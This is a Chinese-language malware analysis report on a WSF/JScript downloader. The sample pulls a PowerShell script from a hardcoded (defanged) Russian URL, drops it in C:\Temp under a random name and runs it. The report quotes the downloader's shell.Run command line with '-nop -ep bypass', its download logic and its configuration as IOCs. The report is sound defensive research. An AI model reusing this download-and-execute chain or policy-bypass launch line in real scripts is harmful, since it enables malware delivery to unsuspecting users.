---
title: "恶意样本分析：WSF PowerShell Downloader（other · wsf · d8911e00）"
published: 2026-11-28
draft: false
description: "恶意（置信度中）：WSF PowerShell Downloader · downloader/dropper · 难度 easy · 动态沙箱 + 静态反编译"
tags: ["WSF","downloader","dropper","Script"]
listTitle: "WSF PowerShell Downloader · d8911e00"
behaviors: ["downloader","dropper"]
formats: ["WSF","Script"]
verdict: "恶意"
confidence: "中"
analysisMethod: "脚本宿主动态分析 + 静态反编译"
category: "恶意样本日报"
lang: "zh"
---

> [!WARNING]
> **判定：恶意** · 家族 **WSF PowerShell Downloader**（存疑） · 置信度 **中**
> 
> 别名：JScript downloader、WSF dropper、PowerShell script downloader
> 
> 脚本为纯下载-投放逻辑：内置 HTTPS 地址，使用 MSXML2.XMLHTTP 同步拉取 PowerShell 脚本，写入 C:\Temp 下随机命名文件，再用 WScript.Shell 以 -nop -ep bypass -file 启动 powershell.exe。动态分析中宿主 cscript.exe 实际解析该域名、发出 GET 请求、创建 C:\Temp\VROVLX9S.ps1 并拉起 PowerShell 子进程，形成完整的下载→落地→执行链，属可直接观测的恶意投递行为。

## 速览

| 项目 | 内容 |
|:--|:--|
| 家族 | **WSF PowerShell Downloader** · 别名 JScript downloader、WSF dropper、PowerShell script downloader · _存疑_ |
| 置信度 | **中** |
| 行为类 | downloader · dropper |
| 难度 | easy |
| 首次出现 | 2026-11-26 11:57:55 |
| 分析方法 | 脚本宿主动态分析 + 静态反编译 |
| 来源 | [MalwareBazaar](https://bazaar.abuse.ch/sample/d8911e00ee875acf893d83b7d54c5212fc04d0aeb36a58bbe0aa6e8132b176dd/) |

## 攻击链

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="攻击链概览" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">内置下载地址与落地目录</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1059.007</text>
<text x="613" y="38" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
<circle cx="26" cy="84" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">确保落地目录存在</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1074.001</text>
<text x="613" y="88" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
<circle cx="26" cy="134" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="134" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">HTTPS 下载 PowerShell 载荷</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1105</text>
<rect x="586" y="123" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="138" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="184" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="184" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">随机文件名写入 C:\Temp</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1105</text>
<rect x="586" y="173" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="188" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="234" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="234" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">拉起 PowerShell 执行载荷</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1059.001</text>
<rect x="586" y="223" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="238" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
</svg>

## 样本标识

| 项目 | 值 |
|:--|:--|
| SHA-256 | `d8911e00ee875acf893d83b7d54c5212fc04d0aeb36a58bbe0aa6e8132b176dd` |
| MD5 | _未记录_ |
| 大小 | 3,721 字节（3.6 KB） |
| 类型 | other · `wsf` |

## 行为分析

共 **7** 条行为，每条都挂了证据；其中 **3** 条静态可得、**4** 条经动态分析取得。

### 1. 内置下载地址与落地目录

`T1059.007` · 置信度 **高** · 静态

JScript 中硬编码下载地址与 C:\Temp\ 目录，并一次性创建 FileSystemObject、WScript.Shell、MSXML2.XMLHTTP 三个 ActiveX 对象作为执行上下文。

> **证据**：off=0x249 freshContext 返回 'hxxps://mebel-leningradka[.]ru/images/pdgzysu/pfnteuz/hgyxsle/55kmk.ps1'、'C:\Temp\'、2；off=0x164/0x1A2/0x1DE 三个 ActiveXObject
> 
> **来源**：`ev-000001`

### 2. 确保落地目录存在

`T1074.001` · 置信度 **高** · 静态

调用 FileSystemObject.FolderExists 判断并在缺失时 CreateFolder 创建 C:\Temp，为后续写文件做准备。

> **证据**：off=0x343 FolderExists；off=0x37B CreateFolder
> 
> **来源**：`ev-000001`

### 3. HTTPS 下载 PowerShell 载荷

`T1105` · 置信度 **高** · 动态

通过 MSXML2.XMLHTTP 同步 GET 请求内置地址，最多尝试 3 次，仅当 status 为 200 时取 responseText 作为载荷。

> **证据**：off=0x513 http.open('GET', address, false)；off=0x54E send；off=0x570 status===200；动态网络日志 03:29:15 GET /images/pdgzysu/pfnteuz/hgyxsle/55kmk.ps1（Host: mebel-leningradka[.]ru）
> 
> **来源**：`ev-000001` · `ref:47f43d0ebf` · `ev-000002`

### 4. 随机文件名写入 C:\Temp

`T1105` · 置信度 **高** · 动态

以 Math.random 生成 8 位大写随机串拼成 .ps1 文件名，用 CreateTextFile 覆盖写入下载内容后关闭句柄。

> **证据**：off=0x783 Math.random.substring(2,10) + '.ps1'；off=0x816 CreateTextFile；动态文件事件 cscript.exe(2112) 03:29:15.381 创建 C:\Temp\VROVLX9S.ps1
> 
> **来源**：`ev-000001` · `ref:47f43d0ebf` · `ev-000002`

### 5. 拉起 PowerShell 执行载荷

`T1059.001` · 置信度 **高** · 动态

用 WScript.Shell.Run 以隐藏窗口、同步等待方式启动 powershell.exe 执行落地脚本，完成下载器到执行阶段的交接。

> **证据**：off=0x89C shell.Run('powershell.exe -nop -ep bypass -file "' + filePath + '"', 0, true)；动态进程事件 03:29:20.727 powershell.exe(2088) 命令行含 -nop -ep bypass -file "C:\Te..."
> 
> **来源**：`ev-000001` · `ref:47f43d0ebf` · `ev-000002`

### 6. 绕过脚本执行策略

`T1562.001` · 置信度 **高** · 动态

启动参数固定带 -nop（无配置）与 -ep bypass（绕过执行策略），使落地脚本无需策略许可即可运行。

> **证据**：off=0x8B8 命令行字面量 '-nop -ep bypass -file'；动态子进程命令行实际携带同一组参数
> 
> **来源**：`ev-000001` · `ref:47f43d0ebf` · `ev-000002`

### 7. 暴露可重配置投递接口

`T1059.007` · 置信度 **高** · 静态

脚本把 run/config/reset 封装为 ScriptAPI：config 可改写 address/directory/maxAttempts，reset 后重放整条下载-落地-执行链。

> **证据**：off=0x99B api.config(key,value) 写入 current[key]；off=0x9A5 reset 调用 freshContext；off=0x9E5 this.ScriptAPI = api
> 
> **来源**：`ev-000001`


## IOC（已去武器化）

### 网络

:::note
**已动态观测到连接**：样本实际向该目标发起 TCP 连接（短时间内多次重试）。
:::

:::caution
**真实服务器侧仍未验证**：上述连接/握手是与本地受控仿真服务完成的，真实 C2 的响应与下发内容仍未知。
:::

| 类型 | 值 | 端口 | 角色 | 证据来源 | 动态观测 |
|:--|:--|--:|:--|:--|:--|
| http | `hxxps://mebel-leningradka[.]ru/images/pdgzysu/pfnteuz/hgyxsle/55kmk[.]ps1` | 443 | download | 动态 | 已观测 |

### 主机

**落地路径**

- `C:\Temp\`
- `C:\Temp\<8位大写随机串>.ps1`

### 配置

| 键 | 值 | 必需 | 证据来源 |
|:--|:--|:--|:--|
| `c2_hosts` | `mebel-leningradka[.]ru` | 是 | 动态 |
| `download_url` | `hxxps://mebel-leningradka[.]ru/images/pdgzysu/pfnteuz/hgyxsle/55kmk[.]ps1` | 是 | 动态 |
| `drop_dir` | `C:\Temp\` | 是 | 动态 |
| `drop_filename_pattern` | `<8位大写字母数字随机串>.ps1` | 是 | 静态 |
| `launch_command` | `powershell.exe -nop -ep bypass -file "<dropped .ps1>"` | 是 | 动态 |
| `retry_count` | `2 (最多 3 次尝试，仅接受 HTTP 200)` | 否 | 静态 |
| `http_client` | `MSXML2.XMLHTTP (同步 GET)` | 是 | 静态 |

## 不应误判

:::important
以下结论**容易被误判**，引用本报告时请注意。

- 不应断言存在持久化：动态窗口内未观测到注册表写入、服务安装或计划任务创建，脚本代码也没有相应逻辑。
- 不应断言具体恶意家族或其第二阶段功能：下载响应由网络模拟提供通用占位内容，真实 PowerShell 载荷未取得。
- 不应断言存在窃密、勒索或横向移动行为：当前证据仅覆盖下载与执行交接。
- 不应把域名解析结果 192.0.2[.]123 当作真实服务器地址：该地址来自沙箱网络重定向。
:::

## 分析方法与局限

| 项目 | 内容 |
|:--|:--|
| 分析方法 | 脚本宿主动态分析 + 静态反编译 |
| 脱壳 | 否 |

**局限与待验证**

1. 默认无真实外网：域名被解析到沙箱地址，下载响应为通用合成页面而非真实 PowerShell 载荷，故第二阶段内容、后续 C2 与最终用途无法确认。
2. 未观察到注册表、服务、计划任务、凭据访问或持久化行为；这些方向在本次动态窗口内为零事件，静态代码亦无对应实现。
3. 下载体落盘后立即被 PowerShell 执行，但内存转储中未保留可还原的原始脚本文本，无法给出 stage2 哈希。
4. 遥测中一条 DNS 事件的时间字段异常，已按进程 GUID 与相邻事件对齐，不影响行为归因。

## 证据索引

<details>
<summary>展开 6 条工具证据</summary>

| 证据 ID | 工具 | 摘要 |
|:--|:--|:--|
| `ev-000001` | 字符串提取 | 抽取 118 条 ASCII 字符串，定位下载地址、C:\Temp、ActiveX 对象、随机文件名与 PowerShell 启动命令行等关键文本。 |
| `ref:47f43d0ebf` | 动态分析平台 | 样本在动态沙箱内引爆并完成收集：宿主 cscript.exe 启动、子进程与文件/网络事件被记录，产物打包归档。 |
| `ev-000002` | evidence.record | 动态归档判读：03:29:12 解析 mebel-leningradka[.]ru，03:29:15 HTTPS GET 55kmk.ps1，03:29:15.381 创建 C:\Temp\VROVLX9S.ps1，03:29:20.727 启动 powershell.exe -nop -ep bypass -file。 |
| `ev-000003` | evidence.record | 下载后进程内存检索：未发现 55kmk 载荷文本，命中通用合成 HTML，说明网络模拟返回占位内容，stage2 未取得。 |
| `c2_evidence:d8911e00` | 连接证据提取 | 动态网络监控记录到 1 次到 mebel-leningradka[.]ru:443 的连接尝试；未捕获完整会话 |
| `telemetry:d8911e00` | 动态遥测 | 动态遥测记录到：监控组件 进程/文件事件 113 条；已过滤工具/系统噪声 22 条 |

</details>

---

_本报告样本不公开，IOC 已去武器化，仅供安全研究。_
